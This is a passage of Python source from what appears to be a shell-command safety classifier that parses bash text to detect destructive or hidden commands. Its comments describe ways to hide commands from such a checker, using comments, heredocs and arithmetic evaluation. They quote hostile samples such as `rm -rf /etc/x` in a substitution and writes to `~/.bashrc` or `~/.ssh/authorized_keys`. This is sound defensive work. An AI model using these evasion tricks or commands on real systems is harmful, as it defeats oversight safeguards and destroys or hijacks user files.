                if quote == "" and following == '"':
                    self.index += 1  # `$"…"` is the double-quoted string; the `$` is not part of it
                    continue
                if following == "(":
                    inner = _JOIN_PAREN
                    if text[index + 2 : index + 3] == "(" and _is_arithmetic(text, index + 1):
                        inner = _JOIN_ARITH
                    # `$((` that is NOT arithmetic (`$(( #)\n … ))`) is a subshell in a substitution. A blank between the
                    # parentheses keeps every later pass, which sees the text after its comments are gone, from
                    # reading it as arithmetic again and lifting nothing from it (CR-08 it4).
                    out.append("$( " if inner == _JOIN_PAREN and text[index + 2 : index + 3] == "(" else "$(")
                    self.index += 2
                    self._nested(out, inner, bool(pending))
                    word_start = False
                    tracker.opaque()
                    continue
                if following == "{":
                    after = text[index + 2 : index + 3]
                    inner = _JOIN_FUNSUB if after and after in " \t\n|" else _JOIN_PARAM
                    single = "quote"
                    in_double = quote == '"' or (kind == _JOIN_PARAM and single != "quote" and quote == "")
                    if in_double and inner == _JOIN_PARAM:
                        single = "literal" if _param_default_operator(text, index + 1) else "unsure"
                    out.append("${")
                    self.index += 2
                    self._nested(out, inner, bool(pending), single)
                    word_start = False
                    tracker.opaque()
                    continue
                if following == "[":
                    out.append("$[")  # deprecated arithmetic: `<<` inside is a shift (CR-03)
                    self.index += 2
                    self._nested(out, _JOIN_BRACKET, bool(pending))
                    word_start = False
                    tracker.opaque()
                    continue
            if quote == '"':
                out.append(char)
                self.index += 1
                quote = "" if char == '"' else quote
                continue
            if char == "'" and kind == _JOIN_PARAM and single != "quote":
                if single == "unsure":
                    self.balanced = False
                else:
                    out.append(char)  # an ordinary character of "${x:-WORD}"
                    self.index += 1
                    word_start = False
                    continue
            if char in "'\"":
                quote = char
                out.append(char)
                self.index += 1
                word_start = False
                tracker.opaque()
                continue
            if char == "<" and text.startswith("<<", index):
                if text.startswith(HERE_STRING_OPERATOR, index):
                    out.append(HERE_STRING_OPERATOR)
                    self.index += len(HERE_STRING_OPERATOR)
                    word_start = False
                    tracker.opaque()
                    continue
                if kind in HEREDOC_KINDS and not bracket:
                    self._heredoc_operator(out, pending, "`" if kind == _JOIN_BACKTICK else "")
                    word_start = True
                    tracker.opaque()
                    continue
            if char in "<>" and text[index + 1 : index + 2] == "(":
                out.append(char + "(")
                self.index += 2
                self._nested(out, _JOIN_PAREN, bool(pending))
                word_start = False
                tracker.opaque()
                continue
            if (
                char == "(" and word_start and kind in HEREDOC_KINDS
                and text[index + 1 : index + 2] == "(" and _is_arithmetic(text, index)
            ):
                out.append("(")  # `(( 1 << 2 ))`: arithmetic, opaque to comments and heredocs (CR-03)
                self.index += 1
                self._nested(out, _JOIN_ARITH, bool(pending))
                word_start = False
                tracker.opaque()
                continue
            if (
                char == "(" and kind in HEREDOC_KINDS and out and out[-1][-1:] == "="
                and ARRAY_ASSIGNMENT_WORD_RE.match(_current_word(out))
                and not _array_literal_is_plain(text, index)
            ):
                # CR-01 / CR-02 / CR-55 (it4): bash reads `NAME=( … )` as words only. An operator, a `<<`
                # or a comment inside is a syntax error after which it carries on at the next line, so the
                # classifier cannot say what runs: the text is asked about as unparsed.
                self.balanced = False
            if char == "\n":
                out.append(char)
                self.index += 1
                word_start = True
                if bracket:
                    self.balanced = False  # `x[` newline … `]=1` is one subscript whose `$(…)` runs (CR-55 it4)
                bracket = 0
                tracker.step(char, nested)
                if pending:
                    self._heredoc_bodies(out, pending)
                    pending = []
                continue
            tracker.step(char, nested)
            if kind in (_JOIN_PAREN, _JOIN_ARITH) and char in "()":
                if char == "(":
                    nested += 1
                elif nested:
                    nested -= 1
                elif kind == _JOIN_PAREN and tracker.at_pattern_end(nested):
                    out.append(char)  # the `)` after a `case` pattern: it closes nothing
                    self.index += 1
                    tracker.pattern_end()
                    word_start = True
                    continue
                else:
                    self.index += 1
                    return "".join(out), True
            elif kind == _JOIN_BRACKET and char in "[]":
                if char == "[":
                    nested += 1
                elif nested:
                    nested -= 1
                else:
                    self.index += 1
                    return "".join(out), True
            elif kind == _JOIN_PARAM and char == "}":
                self.index += 1
                return "".join(out), True
            elif kind == _JOIN_FUNSUB:
                if char == "}" and not nested:
                    self.index += 1
                    return "".join(out), True
                if char == "{" and word_start and text[index + 1 : index + 2] in (" ", "\t", "\n"):
                    nested += 1
                elif char == "}":
                    nested -= 1
            if char == "#" and comments and word_start:
                end = index
                while end < size and text[end] != "\n":
                    if kind == _JOIN_BACKTICK and text[end] == "`":
                        break
                    escaped = text[end] == "\\" and text[end + 1 : end + 2] not in ("", "\n")
                    end += 2 if escaped else 1
                dropped = text[index:end]
                if (
                    any(c in dropped for c in COMMENT_HAZARD_CHARS)
                    or any(opener in dropped for opener in COMMENT_HAZARD_OPENERS)
                    or (self.delicate and any(c in dropped for c in COMMENT_HAZARD_DELICATE_CHARS))
                    or (self.delicate and any(w.startswith(COMMENT_HAZARD_WORD_START) for w in dropped.split()))
                ):
                    self.hazard = True
                self.index = end
                continue
            previous = out[-1][-1:] if out else ""
            if char == "[" and previous and previous in IDENTIFIER_CHARS:
                bracket += 1
            elif char == "]" and bracket:
                bracket -= 1
            out.append(char)
            self.index += 1
            group_closed = False
            if char == "(":
                groups += 1 if word_start else 0
            elif char == ")" and groups:
                groups -= 1
                group_closed = True
            # A `)` that closes a bare group ends the word, so a `#` after it is a comment
            # (`(rm x)#c`, `)#<<E`); one that closes `$(`, `x=(` or `@(` never reaches here as a group.
            word_start = char in BASH_BLANKS or char in COMMENT_WORD_STARTS or group_closed
        if quote:
            self.balanced = False
        return "".join(out), False

    def _nested(self, out: list[str], kind: int, outer_pending: bool = False, single: str = "quote") -> None:
        """Scan a nested context and append its text and closer to ``out``.

        A newline inside it while the enclosing line still owes a heredoc body is a layout whose body
        starts are not certain, so the text is flagged instead of guessed (CR-01)."""
        start = self.index
        body, closed = self.scan(kind, single)
        out.append(body)
        if closed:
            out.append(_JOIN_CLOSERS[kind])
        else:
            self.balanced = False
        if outer_pending and "\n" in self.text[start : self.index]:
            self.balanced = False

    def _heredoc_operator(self, out: list[str], pending: list[list], closer: str = "") -> None:
        """A ``<<`` / ``<<-`` at ``self.index`` that is a heredoc operator: queue its delimiter.

        The operator and its word are replaced by a blank; the body is taken at the next newline of
        this context (:meth:`_heredoc_bodies`)."""
        text = self.text
        index = self.index + 2
        dash = text[index : index + 1] == "-"
        if dash:
            index += 1
        while index < len(text) and text[index] in " \t":
            index += 1
        delimiter, quoted, end, ok = _read_heredoc_delimiter(text, index, closer)
        if end == index and ok:
            out.append("<<")  # no word at all: bash refuses it, and nothing is queued
            self.index = index
            return
        self.index = end
        out.append(" ")
        if not ok:
            self.balanced = False  # an unclosed quote in the delimiter
            return
        pending.append([delimiter, dash, not quoted, len(out) - 1])

    def _heredoc_bodies(self, out: list[str], pending: list[list]) -> None:
        """Consume the bodies of the queued heredocs, which start at ``self.index`` (after a newline).

        A body line ends its heredoc only when it is exactly the delimiter (tabs stripped for ``<<-``;
        trailing blanks tolerated, which can only end a body EARLIER than bash does). When the
        delimiter never appears, nothing is consumed: the lines are classified as the commands they
        would be if the reading were wrong (CR-01), where the old scanner swallowed the rest of the
        text."""
        text, size = self.text, len(self.text)
        for delimiter, dash, expand, slot in pending:
            start = position = self.index
            while position < size:
                newline = text.find("\n", position)
                line_end = size if newline == -1 else newline
                line = text[position:line_end]
                if (line.strip() if dash else line.rstrip()) == delimiter:
                    break
                position = line_end + 1
            else:
                return
            self.index = size if newline == -1 else newline + 1
            if expand:
                # An unquoted delimiter: bash expands the body, so `$(…)` and backticks in it RUN (CR-51).
                # They go back into the text as here-string operands of the same command, where the
                # lifter classifies them; every other word of the body stays data.
                found = self._body_substitutions(text[start:position])
                if found:
                    out[slot] = " " + " ".join(f"<<< {piece}" for piece in found) + " "

    def _body_substitutions(self, body: str) -> list[str]:
        """The command substitutions an unquoted heredoc body would run, each as the text bash reads.

        Quotes mean nothing in a body, a backslash escapes the next character (``\\$(`` runs nothing), and
        a plain ``${x}`` is not a substitution."""
        scan = _JoinScan(body, self.strip_comments, self.delicate)
        found: list[str] = []
        while scan.index < len(body):
            index = scan.index
            char, following = body[index], body[index + 1 : index + 2]
            piece: list[str] = []
            if char == "\\":
                scan.index += 2
                continue
            if char == "`":
                piece.append("`")
                scan.index += 1
                scan._nested(piece, _JOIN_BACKTICK)
            elif char == "$" and following == "(":
                inner = _JOIN_PAREN
                if body[index + 2 : index + 3] == "(" and _is_arithmetic(body, index + 1):
                    inner = _JOIN_ARITH
                piece.append("$(")
                scan.index += 2
                scan._nested(piece, inner)
            elif char == "$" and following == "{":
                after = body[index + 2 : index + 3]
                inner = _JOIN_FUNSUB if after and after in " \t\n|" else _JOIN_PARAM
                piece.append("${")
                scan.index += 2
                scan._nested(piece, inner)
                if inner == _JOIN_PARAM and "$(" not in piece[1] and "`" not in piece[1]:
                    piece = []
            elif char == "$" and following == "[":
                piece.append("$[")
                scan.index += 2
                scan._nested(piece, _JOIN_BRACKET)
            else:
                scan.index += 1
                continue
            if piece:
                found.append("".join(piece))
        self.balanced = self.balanced and scan.balanced
        self.hazard = self.hazard or scan.hazard
        return found


def _join_continuations(text: str) -> str:
    """Drop each backslash-newline pair and each comment, as the shell does.

    The old blanket ``text.replace("\\\n", "")`` also removed the pair inside a single-quoted
    word and mis-paired ``\\\\`` + newline, so a ``sed`` script written ``a x\\\\`` newline
    ``w ~/.bashrc`` reached the sed scanner with its second command glued onto the first (Phase 10,
    D-54). A backslash escapes the character after it, so ``\\\\`` is a pair and the newline that
    follows it is a real newline; single quotes keep every character, double quotes drop the pair.

    Comments (CR-03 / CR-52, T-10-16): an unquoted ``#`` at the start of a word runs to the end of the
    line and no further, so ``ls # c\\`` newline ``rm x`` runs ``rm x`` and ``ls # don't`` newline
    ``rm x`` does too. The comment text is dropped here, in the same pass that tracks quotes, so an
    apostrophe, a bracket or a trailing backslash in it can neither swallow the next line nor open a
    quote the splitter would carry to the end of the text. The newline is kept.

    The stripper must never HIDE a command, so it errs toward keeping text (CR-01 / CR-02 / CR-51): a
    ``#`` opens a comment only after bash's own blanks (space, tab, newline), ``;``, ``&``, ``|`` or
    ``(``, never after ``)``, and never inside quotes, ``${ … }``, ``$(( … ))`` or after a character
    ``str.isspace()`` calls a space and bash does not (NBSP, CR, VT). ``$( … )`` and backtick bodies
    are scanned as contexts of their own, also inside double quotes (CR-03, CR-51): a comment there
    ends at the newline, or at the closing backtick.

    When a quote or substitution never closes, the text cannot be trusted to split where bash splits
    it, and the result leads with :data:`UNPARSED_SHELL_SIGNATURE` as a command of its own.
    """
    return _join(text)[0]


def _has_delicate_construct(text: str) -> bool:
    """Does the text hold a ``[[ ]]``, a ``(( ))`` or an extglob group (:data:`DELICATE_CONSTRUCT_OPENERS`)?"""
    return any(opener in text for opener in DELICATE_CONSTRUCT_OPENERS)


def _join(text: str, *, strip_comments: bool = True) -> tuple[str, bool]:
    """:func:`_join_continuations`, and whether a comment that could hold a command was dropped.

    ``strip_comments=False`` leaves every ``#`` in the text, as ordinary characters: the reading that
    cannot hide anything behind a comment the stripper invented."""
    scan = _JoinScan(text, strip_comments)
    joined, _ = scan.scan(_JOIN_TOP)
    if not scan.balanced:
        joined = f"{UNPARSED_SHELL_SIGNATURE}\n{joined}"
    return joined, scan.hazard


MAX_GROUP_DEPTH = 64
"""How many groups, subshells and substitutions may be open at once before the text is not read (WR-01 / WR-51
it4). Splitting a nest of ``{ { { … } } }`` re-reads the text once per level and once per brace in it, so the time
grows with the cube of the depth (a 4 KB nest took 5 s, a 10 KB one 20 s on the event loop's thread), and no
command written by a person is anywhere near this deep. Deeper text gets the unparsed-shell placeholder, which
asks in every mode."""


def _nesting_too_deep(text: str) -> bool:
    """Does the text open more than :data:`MAX_GROUP_DEPTH` ``(`` / ``{`` / ``$(`` / ``${`` at once?

    One pass, quotes and escapes skipped. It only has to be a bound, not a parse: it over-counts a ``(`` that is
    a literal character, which can only make a very deep text ask."""
    depth = 0
    index = 0
    size = len(text)
    quote = ""
    while index < size:
        char = text[index]
        if quote == "'":
            quote = "" if char == "'" else quote  # no escapes inside single quotes: `'\'` is a whole string
            index += 1
            continue
        if char == "\\":
            index += 2
            continue
        if char in "'\"" and not quote:
            quote = char
        elif char == '"' and quote == '"':
            quote = ""
        elif quote == '"':
            if char == "$" and text[index + 1 : index + 2] in ("(", "{"):
                depth += 1
                index += 1
            elif char in ")}" and depth:
                depth -= 1
        elif char in "({":
            depth += 1
        elif char in ")}" and depth:
            depth -= 1
        if depth > MAX_GROUP_DEPTH:
            return True
        index += 1
    return False


EVALUATION_CONTEXT_RE = re.compile(
    r"\$\(\(|\$\[|\(\(|\blet\b|\bdeclare\b|\btypeset\b|\blocal\b|\bprintf\s+-v|\bunset\b|@P\b|\bPS4=|\$\{[^}]*\["
    r"|\[\[.*\s-(?:eq|ne|lt|gt|le|ge)\s|=\(\s*\["
)
"""Where bash evaluates the VALUE of a variable (or an operand) as code: arithmetic (``$(( ))``, ``$[ ]``, ``(( ))``,
``let``, ``declare -i``, ``[[ -eq ]]``, an array subscript), ``${v@P}`` and ``PS4``. An array subscript there is
expanded first, so a literal ``x[$(cmd)]`` runs ``cmd`` (CR-06 it5)."""


def _literal_substitutions(
    text: str, settings: GateSettings, cwd: _Cwd | None
) -> list[ShellSegment]:
    """CR-06 (it5): the commands inside single-quoted literals of a text that also evaluates values as code.

    ``a='x[$(rm -rf /etc/x)]'; echo $((a))`` stores inert text and then has bash evaluate it. Only the form where the
    literal stands in the same command text is read; a value that arrives at run time (``read n < file``) is the
    residual named in SECURITY.md. The substitutions of each literal are classified as the commands they would be."""
    found: list[ShellSegment] = []
    index = 0
    size = len(text)
    while index < size:
        char = text[index]
        if char == "\\":
            index += 2
        elif char == '"':
            end = index + 1
            while end < size and text[end] != '"':
                end += 2 if text[end] == "\\" else 1
            index = end + 1
        elif char == "'":
            end = text.find("'", index + 1)
            end = size if end == -1 else end
            literal = text[index + 1 : end]
            if "$(" in literal or "`" in literal or "${ " in literal:
                _, lifted = _lift_substitutions(literal, settings, (cwd or _Cwd()).copy())
                found.extend(lifted)
            index = end + 1
        else:
            index += 1
    return found


def _classify_command_text(
    text: str, settings: GateSettings, cwd: _Cwd | None = None
) -> tuple[list[ShellSegment], list[str]]:
    """Join, strip comments and classify one command text — twice when a comment dropped could hide one.

    The comment stripper must never be able to HIDE a command (T-10-16). It is made to follow bash
    closely, but a ``#`` is not a comment in every context (a ``[[ =~ ]]`` regex, an extglob group).
    So when it dropped a comment holding ``;``, ``&``, ``|``, a backtick, ``<``, ``>``, ``$(`` or a word
    that starts with ``-`` (a redirection or a flag bash still runs, UF-1), the
    text is also classified with every ``#`` kept, and the segments of that second reading that the
    first lacks are added — but only the ones that matter (destructive, writing, an inline program,
    a pipe into a shell, an environment redirect). In the second reading a real comment is text: its
    words are unfamiliar programs and an apostrophe in it is an open quote, which says nothing about
    what bash runs. So a second reading that does not balance is not used (the first one stands, as
    the only reading bash can have run), and the words of a comment never add a segment merely for
    being unfamiliar (WR-02 / WR-52, WR-53).
    """
    if _nesting_too_deep(text):  # before the join, whose scan recurses once per level too
        return _classify_text(UNPARSED_SHELL_SIGNATURE, settings, cwd)
    joined, hazard = _join(text)
    second_cwd = cwd.copy() if (hazard and cwd is not None) else None
    segments, dropped = _classify_text(joined, settings, cwd)
    if EVALUATION_CONTEXT_RE.search(joined):
        segments = [*segments, *_literal_substitutions(joined, settings, cwd)]
    if hazard:
        kept, _ = _join(text, strip_comments=False)
        if not kept.startswith(UNPARSED_SHELL_SIGNATURE):
            more, _ = _classify_text(kept, settings, second_cwd)
            segments = [*segments, *(
                segment for segment in more
                if segment not in segments and not (segment.argv and segment.argv[0].startswith("#")) and (
                    segment.destructive or segment.write_targets or segment.inline_interpreter
                    or segment.pipe_to_shell or segment.env_redirect
                )
            )]
    return segments, dropped


# ------------------------------------------------------- working directory (finding R2a)

class _Cwd:
    """The directory the next segment runs in, carried along one top-level sequence.

    ``path`` is the directory as WRITTEN (``~/.ssh``, ``/tmp``, or a relative ``build``), or None
    for "wherever the command started" — the workspace, which is what the verdict resolves a bare
    relative target against. ``unresolvable`` means a ``cd`` whose target cannot be read off the
    command text (``cd $D``, ``cd "$(…)"``, ``popd``), which makes every later relative write
    unresolvable rather than silently workspace-local.

    Mutable on purpose: ``;``/``&&``/``||``/newline continue one shell, so a ``cd`` in front
    changes what follows it. A ``( … )`` subshell and a function body get a :meth:`copy`, because
    their ``cd`` does not outlive them; a ``{ … }`` group shares this object, because its does.

    ``env_redirect`` rides the same carrier (Phase 10, D-28): the shell's assignment scope is the
    same scope, so ``PATH=./d; ls`` taints the ``ls`` and ``( PATH=./d ); ls`` does not. It is only
    ever set, never cleared.

    ``cdpath`` is the same kind of fact for ``CDPATH`` (CR-54 it4): the value the command text last gave it (None:
    never), because a bare relative ``cd NAME`` lands wherever ``$CDPATH`` says. ``cd_functions``
    maps the names of functions and aliases defined in this shell whose body changes the directory to the absolute
    directory the body ends in (None: unknown); calling one moves the shell there (the body is classified at its
    definition with a copy of this object).
    """

    __slots__ = ("path", "unresolvable", "env_redirect", "cdpath", "cd_functions")

    def __init__(
        self, path: str | None = None, unresolvable: bool = False, env_redirect: bool = False,
        cdpath: str | None = None, cd_functions: Mapping[str, str | None] | None = None,
    ) -> None:
        self.path = path
        self.unresolvable = unresolvable
        self.env_redirect = env_redirect
        self.cdpath = cdpath
        self.cd_functions: dict[str, str | None] = dict(cd_functions or {})

    def copy(self) -> _Cwd:
        return _Cwd(self.path, self.unresolvable, self.env_redirect, self.cdpath, self.cd_functions)

    def call(self, name: str) -> None:
        """Run the function or alias ``name`` if it changes the directory: it ends where its body did."""
        if name not in self.cd_functions:
            return
        end = self.cd_functions[name]
        if end is None:
            self.unresolvable = True
        else:
            self.path, self.unresolvable = end, False


def _apply_cd(cwd: _Cwd, argv: list[str]) -> None:
    """Move ``cwd`` the way this ``cd``/``pushd`` moves the shell (PRD §3.2 step 6, finding R2a). On Windows a folder
    named through a device prefix (``//?/C:/x``) is read as the plain folder after it, as Git Bash opens it."""
    arguments = [
        token for token in argv[1:]
        if token == PREVIOUS_DIRECTORY or not token.startswith("-")
    ]
    target = without_device_prefix(arguments[0]) if arguments else None
    if target is None:
        cwd.path, cwd.unresolvable = HOME_DIRECTORY, False
        return
    if target == PREVIOUS_DIRECTORY or any(bad in target for bad in UNRESOLVABLE_TARGET_CHARS):
        cwd.unresolvable = True
        return
    if ABSOLUTE_PATH_RE.match(target):
        cwd.path, cwd.unresolvable = _normalize(target), False
    elif _searches_cdpath(target) and (
        cwd.cdpath is not None or os.environ.get(CDPATH_VARIABLE)
    ):
        # CDPATH decides which directory a bare relative name means (CR-54 it4). The environment's own value is
        # not read (it is the harness's, may hold several entries and can differ from the child's): unknown.
        found = _cdpath_target(cwd.cdpath, target) if cwd.cdpath is not None else None
        if found is None:
            cwd.unresolvable = True
        elif found == target and not cwd.unresolvable:
            cwd.path = _normalize(posixpath.join(cwd.path, target) if cwd.path else target)
        else:
            cwd.path, cwd.unresolvable = _normalize(found), False
    elif not cwd.unresolvable:
        cwd.path = _normalize(posixpath.join(cwd.path, target) if cwd.path else target)


CDPATH_VARIABLE = "CDPATH"
CDPATH_UNKNOWN = "$"
"""The value standing for a ``CDPATH`` the text assigns but the classifier cannot read; it holds a ``$``."""


def _searches_cdpath(target: str) -> bool:
    """Does ``cd TARGET`` consult ``$CDPATH``? Every relative name but ``.``/``..`` and the ``./`` / ``../`` forms."""
    return target not in (".", "..") and not target.startswith(("./", "../", "~"))


def _assigned_cdpath(argv: Sequence[str], assignments: Sequence[str]) -> str | None:
    """The value this command gives ``CDPATH`` for the rest of the shell, or None if it does not assign it.

    Any spelling counts, inline prefix included (over-reporting is the safe direction here): a bare or
    prefix ``CDPATH=…``, ``export``/``declare``/``typeset``/``readonly``/``local`` of it or of a computed
    name, ``printf -v CDPATH`` and ``read CDPATH``. The value is as written; ``CDPATH_UNKNOWN`` stands for
    one that cannot be read (appended, computed, read from input). CR-54 it4."""
    value: str | None = None
    candidates = list(assignments)
    if argv and argv[0] in ENV_CARRIER_DECLARERS:
        candidates.extend(argv[1:])
        if any(_has_computed_name(token) for token in argv[1:]):
            return CDPATH_UNKNOWN
    for token in candidates:
        name, equals, text = token.partition("=")
        if name.removesuffix("+") != CDPATH_VARIABLE or not equals:
            continue
        value = CDPATH_UNKNOWN if name.endswith("+") or any(c in text for c in "$`") else text
    if argv and argv[0] == "printf" and _printf_variable(argv) == CDPATH_VARIABLE:
        value = CDPATH_UNKNOWN
    if argv and argv[0] == "read" and CDPATH_VARIABLE in _read_variables(argv):
        value = CDPATH_UNKNOWN
    return value


def _cdpath_target(cdpath: str, target: str) -> str | None:
    """Where ``cd TARGET`` lands under ``CDPATH=cdpath`` when that can be read: one absolute or ``~`` entry
    (bash tries it first and falls back to the current directory, which the boundary covers). None = unknown."""
    if not cdpath:
        return target
    if ":" in cdpath or CDPATH_UNKNOWN in cdpath:
        return None
    if cdpath == ".":
        return target
    if cdpath.startswith("~") or ABSOLUTE_PATH_RE.match(cdpath):
        return posixpath.join(cdpath, target)
    return None


DIRECTORY_WORD_RE = re.compile(r"(?<![\w$./~-])(?:cd|pushd|popd)(?![\w./~-])")


def _text_changes_directory(text: str) -> bool:
    """Does any word of this shell text look like ``cd``, ``pushd`` or ``popd``? Over-reading is the safe direction."""
    return DIRECTORY_WORD_RE.search(text) is not None


def _body_changes_directory(argv: Sequence[str]) -> bool:
    """Is any word of ``alias NAME='…cd…'`` a directory change?"""
    return any(word in DIRECTORY_CHANGE_COMMANDS or word in DIRECTORY_RESTORE_COMMANDS for word in argv)


def _resolve_target(cwd: _Cwd, target: str) -> tuple[str, bool]:
    """Join a write target onto the directory it is written in — (target, unresolvable).

    PRD §3.2 step 8 reports targets as written; this only supplies the directory the shell is
    standing in, so the verdict resolves ``~/.ssh/authorized_keys`` rather than a bare
    ``authorized_keys`` it would place in the workspace (finding R2a).
    """
    if not target or ABSOLUTE_PATH_RE.match(target):
        return target, False
    if cwd.unresolvable:
        return target, True
    if cwd.path is None:
        return target, False
    return _normalize(posixpath.join(cwd.path, target)), False


def _normalize(path: str) -> str:
    """Collapse ``.`` and ``..`` in a joined path, keeping the spelling (tilde included).

    A ``..`` never pops the tilde word itself (``~/..`` and ``~root/..`` stay as written): the verdict expands the
    tilde and resolves the rest, which is the parent of the home directory, not the workspace (CR-52 it5)."""
    if not path:
        return path
    if path.startswith("~"):
        head, _, rest = path.partition("/")
        tail = posixpath.normpath(rest) if rest else ""
        return head if tail in ("", ".") else posixpath.join(head, tail)
    return posixpath.normpath(path)


# --------------------------------------------------------------------------- step 3

class _Raw:
    """One top-level command as the splitter found it, plus whether a pipe fed it."""

    __slots__ = ("text", "piped")

    def __init__(self, text: str, piped: bool) -> None:
        self.text = text
        self.piped = piped


def _quoted_substitution_end(text: str, index: int) -> int | None:
    """If a substitution opens at ``index`` inside a double-quoted string, the index just past it, else None.

    ``$(``, ``${`` and a backtick are read with the helpers the unquoted path uses, so the quotes inside them
    are balanced on their own (CR-07 it4)."""
    char = text[index]
    if char == "$" and text[index + 1 : index + 2] == "(":
        return _matching(text, index + 1) + 1
    if char == "$" and text[index + 1 : index + 2] == "{":
        return _matching_brace(text, index + 1, True) + 1
    if char == "`":
        return _closing_backtick(text, index) + 1
    return None


def _split_top_level(text: str, track_braces: bool = True) -> list[_Raw]:
    """PRD §3.2 step 3: split at top-level ``&&``, ``||``, ``;``, ``|``, ``&`` and newline.

    Quotes, backslash escapes and backticks suspend splitting (``echo "a; b"`` is one
    command), and ``( )`` / ``{ }`` groups are kept whole for the caller to recurse into.

    A ``{`` opens a group only in command position (:func:`_command_position`) and followed by a blank;
    anywhere else it is a word (``echo { ; rm x`` prints ``{`` and runs ``rm``). If a group never
    closes, the text is split again with brace tracking off, so a brace that was wrongly taken for
    a group can only make the splitter split MORE (CR-04 / CR-53).
    """
    parts: list[_Raw] = []
    buffer: list[str] = []
    piped = False
    braces = 0
    index = 0
    quote: str | None = None
    mark = 0  # buffer index where the current command began: after the last separator or counted `{` (CR-53 it5)

    def flush(next_piped: bool) -> None:
        nonlocal piped, buffer, mark
        parts.append(_Raw("".join(buffer), piped))
        buffer = []
        mark = 0
        piped = next_piped

    while index < len(text):
        char = text[index]
        if quote:
            if quote == '"' and (end := _quoted_substitution_end(text, index)) is not None:
                # A `$( … )`, `${ … }` or backtick body inside double quotes is a fresh quote context: a `"` in it
                # opens and closes inner quotes, it does not end this string, and a `;` there is not ours (CR-07 it4).
                buffer.append(text[index:end])
                index = end
                continue
            buffer.append(char)
            if char == "\\" and quote in ('"', "`") and index + 1 < len(text):
                buffer.append(text[index + 1])
                index += 2
                continue
            if char == quote:
                quote = None
            index += 1
            continue
        if char == "\\" and index + 1 < len(text):
            buffer.append(text[index : index + 2])
            index += 2
            continue
        if char in "'\"`":
            quote = char
            buffer.append(char)
            index += 1
            continue
        if char == "$" and text[index + 1 : index + 2] == "{":
            # A parameter expansion (or a bash 5.3 funsub) is one unit: `${x:-(}` opens no group and
            # the `;` of `${ cmd; }` splits nothing (WR-01).
            end = _matching_brace(text, index + 1)
            buffer.append(text[index : end + 1])
            index = end + 1
            continue
        previous = buffer[-1][-1:] if buffer else ""
        if (
            char == "c" and text.startswith("case", index)
            and text[index + 4 : index + 5] in (" ", "\t", "\n") and previous in GROUP_BRACE_BEFORE
            and _command_position("".join(buffer[mark:]))
        ):
            # `case x in a) rm y;; esac` is one command: its `;;`, `|` and `)` split nothing.
            end = _case_end(text, index)
            buffer.append(text[index:end])
            index = end
            continue
        if char == "(":
            # A parenthesised unit (`$(…)`, `<(…)`, `( … )`, `f()`, `x=(…)`) is taken whole, so the `;;` and
            # `)` of a `case` inside it split nothing.
            end = _matching(text, index)
            buffer.append(text[index : end + 1])
            index = end + 1
            continue
        if (
            char == "{" and track_braces and previous in GROUP_BRACE_BEFORE
            and text[index + 1 : index + 2] in GROUP_BRACE_AFTER
            and _command_position("".join(buffer[mark:]))
        ):
            # Only a `{` that is a word of its own, where a command may start, opens a group;
            # `{#`, `{a,b}`, `x{y` and the `{` of `echo { ; rm x` do not. The question is asked of the text
            # since the current command began, not since the last flush: inside `f() { g() {` the inner `{`
            # follows `g()`, not `f() { g()` (CR-53 it5).
            braces += 1
            buffer.append(char)
            mark = len(buffer)
            index += 1
            continue
        if char == "}" and braces and previous in GROUP_BRACE_BEFORE:
            braces -= 1
            buffer.append(char)
            index += 1
            continue
        if braces == 0:
            pair = text[index : index + 2]
            if char in "<>" or (char == "&" and text[index + 1 : index + 2] == ">"):
                # A redirection operator, fd duplication included: the `&` of `2>&1` or
                # `&> log` belongs to the operator, not to the `&` separator. Splitting
                # there invented a phantom `1` command and an empty write target.
                buffer.append(char)
                index += 1
                while index < len(text) and text[index] in REDIRECTION_OPERATOR_CHARS:
                    buffer.append(text[index])
                    index += 1
                continue
            if pair in ("&&", "||"):
                flush(False)
                index += 2
                continue
            if char == "|":
                flush(True)
                index += 1 + (1 if pair == "|&" else 0)
                continue
            if char in ";\n&":
                flush(False)
                index += 1
                continue
        buffer.append(char)
        index += 1
        if braces and char in ";\n&|":
            mark = len(buffer)  # a separator inside a group starts the next command of that group
    flush(False)
    if braces and track_braces:
        return _split_top_level(text, track_braces=False)
    return parts


def _skip_word_part(text: str, index: int) -> int:
    """The index after the quote, escape or substitution that starts at ``index``; ``index + 1`` if none."""
    char = text[index]
    if char == "\\":
        return index + 2
    if char in "'\"":
        end = index + 1
        while end < len(text) and text[end] != char:
            end += 2 if (char == '"' and text[end] == "\\") else 1
        return end + 1
    if char == "`":
        return _closing_backtick(text, index) + 1
    if char == "$" and text[index + 1 : index + 2] == "(":
        return _matching(text, index + 1) + 1
    if char == "$" and text[index + 1 : index + 2] == "{":
        return _matching_brace(text, index + 1) + 1
    return index + 1


def _case_end(text: str, start: int) -> int:
    """The index just past the ``esac`` that closes the ``case`` at ``start`` (end of text if none)."""
    tracker = _CaseTracker()
    depth = 0
    index = start
    opened = False
    while index < len(text):
        step = _skip_word_part(text, index)
        if step != index + 1 or text[index] in "\\'\"`":
            tracker.opaque()
            index = step
            continue
        char = text[index]
        tracker.step(char, depth)
        if tracker.starts:
            opened = True
        elif opened:
            return index
        if char == "(":
            depth += 1
        elif char == ")" and not tracker.at_pattern_end(depth):
            depth = max(0, depth - 1)
        elif char == ")":
            tracker.pattern_end()
        index += 1
    tracker.step(" ", depth)
    return len(text)


def _case_pattern_end(text: str, start: int) -> int:
    """The index of the ``)`` that ends the pattern list starting at ``start``; -1 if none."""
    depth = 0
    index = start
    while index < len(text):
        step = _skip_word_part(text, index)
        if step != index + 1 or text[index] in "\\'\"`":
            index = step
            continue
        char = text[index]
        if char == "(":
            depth += 1
        elif char == ")":
            if depth == 0:
                return index
            depth -= 1
        index += 1
    return -1


def _case_clause_end(text: str, start: int) -> tuple[int, int] | None:
    """(end of the clause body, index to continue from) for the body starting at ``start``.

    The body ends at the ``;;`` / ``;&`` / ``;;&`` of its own clause, or before the ``esac`` that closes
    the whole ``case`` (then the continue index is that ``esac``'s end). A ``case`` nested in the body
    keeps its own terminators. None when neither is found."""
    tracker = _CaseTracker()
    depth = 0
    index = start
    while index < len(text):
        step = _skip_word_part(text, index)
        if step != index + 1 or text[index] in "\\'\"`":
            tracker.opaque()
            index = step
            continue
        char = text[index]
        if char == ";" and depth == 0 and not tracker.starts:
            for terminator in (";;&", ";;", ";&"):
                if text.startswith(terminator, index):
                    return index, index + len(terminator)
        tracker.step(char, depth)
        if tracker.stray:
            return index - 4, index - 4
        if char == "(":
            depth += 1
        elif char == ")" and not tracker.at_pattern_end(depth):
            depth = max(0, depth - 1)
        elif char == ")":
            tracker.pattern_end()
        index += 1
